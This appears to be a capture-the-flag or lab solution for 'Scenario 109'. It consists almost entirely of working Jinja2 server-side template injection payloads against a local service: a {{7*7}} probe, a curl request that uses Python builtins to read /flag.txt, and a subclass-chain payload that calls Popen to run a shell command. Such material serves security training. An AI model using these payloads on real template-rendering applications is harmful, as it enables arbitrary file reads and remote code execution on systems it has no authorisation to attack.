# Scenario 109 — Jinja2 SSTI

```
curl 'http://localhost:8109/greet?name={{7*7}}'   # confirms 49
curl --data-urlencode "name={{request.application.__globals__.__builtins__.open('/flag.txt').read()}}" \
     -G http://localhost:8109/greet
```
or via subclasses chain:
```
{{ ''.__class__.__mro__[1].__subclasses__()[<id_of_Popen>](['cat','/flag.txt'],stdout=-1).communicate()[0] }}
```
